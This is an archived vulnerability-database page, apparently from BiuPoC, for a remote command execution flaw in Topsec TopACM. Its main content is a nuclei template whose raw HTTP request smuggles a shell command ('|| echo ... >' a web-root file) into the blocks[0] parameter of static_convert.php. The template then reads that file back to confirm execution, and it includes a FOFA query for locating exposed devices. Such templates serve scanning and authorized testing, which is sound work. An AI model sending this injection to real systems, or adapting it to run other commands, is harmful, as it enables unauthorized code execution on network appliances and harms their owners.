---
title: 'topsec-topacm-rce: Topsec Topacm - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: 天融信
product: Topsec Topacm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topacm-rce.yaml
biupoc_url: https://poc.biu.life/ti/hc-uZIdfaau640M7O9xy44RcAE687Pnf5SBYKRVBqNCnNYXXMCKcSgz8kG2IDSmCp0FSN-MZ09GPN9LkseNZbEN2utw4i7vb1w
references:
- https://s4e.io/tools/topsec-topacm-remote-code-execution
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-25533
- https://www.sentinelone.com/vulnerability-database/cve-2026-4170/
- https://cve.imfht.com/detail/CVE-2026-4170?lang=en
- https://vuldb.com/?submit.769768
- https://vuldb.com/?id.351077
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/TopSec_TopACM_Remote_Command_Execution.go
- https://www.linkedin.com/posts/offseq_offseq-cybersecurity-vulnerability-activity-7438871751268274177-YaAG
- https://www.sans.org/newsletters/at-risk/xxvi-11
---

# topsec-topacm-rce: Topsec Topacm - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hc-uZIdfaau640M7O9xy44RcAE687Pnf5SBYKRVBqNCnNYXXMCKcSgz8kG2IDSmCp0FSN-MZ09GPN9LkseNZbEN2utw4i7vb1w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Topsec Topacm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tianrongxin Internet Behavior Management System static_convert.php remote command execution vulnerability

## PoC

```yaml
id: topsec-topacm-rce

info:
  name: Topsec Topacm - Remote Code Execution
  author: SleepingBag945
  severity: critical
  description: |
    Tianrongxin Internet Behavior Management System static_convert.php remote command execution vulnerability
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/TRXController.java
    - https://github.com/Phuong39/2022-HW-POC/blob/main/%E5%A4%A9%E8%9E%8D%E4%BF%A1-%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FRCE.md
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="ActiveXObject" && body="dkey_login" && body="repeat-x"
  tags: rce,topsec,topacm,intrusive,vuln

http:
  - raw:
      - |
        GET /view/IPV6/naborTable/static_convert.php?blocks[0]=||%20echo%20%27{{randstr}}%27%20%3E%20/var/www/html/config_application.txt%0a HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /config_application.txt HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body_2
        words:
          - "{{randstr}}"

      - type: word
        part: header_2
        words:
          - text/plain

      - type: status
        part: header_2
        status:
          - 200
# digest: 4b0a004830460221009eb5d589887ba1a6c66d8791bf73537123025740e761ee7325f3d5c9aef15d6d022100d744b9e3fcdbfd0faf3f66f9607ce266209f21d4e07ad927a6221874ac4f88e3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_topsec-topacm-rce-topsec-topacm-remote-code-execution.yaml`](../../pocs/2025/2025_topsec-topacm-rce-topsec-topacm-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/topsec/topsec-topacm-rce.yaml
- https://s4e.io/tools/topsec-topacm-remote-code-execution
- https://dbugs.ptsecurity.com/vulnerability/PT-2026-25533
- https://www.sentinelone.com/vulnerability-database/cve-2026-4170/
- https://cve.imfht.com/detail/CVE-2026-4170?lang=en
- https://vuldb.com/?submit.769768
- https://vuldb.com/?id.351077
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/cqr-cryeye-forks/goby-pocs/blob/main/TopSec_TopACM_Remote_Command_Execution.go
- https://www.linkedin.com/posts/offseq_offseq-cybersecurity-vulnerability-activity-7438871751268274177-YaAG
- https://www.sans.org/newsletters/at-risk/xxvi-11
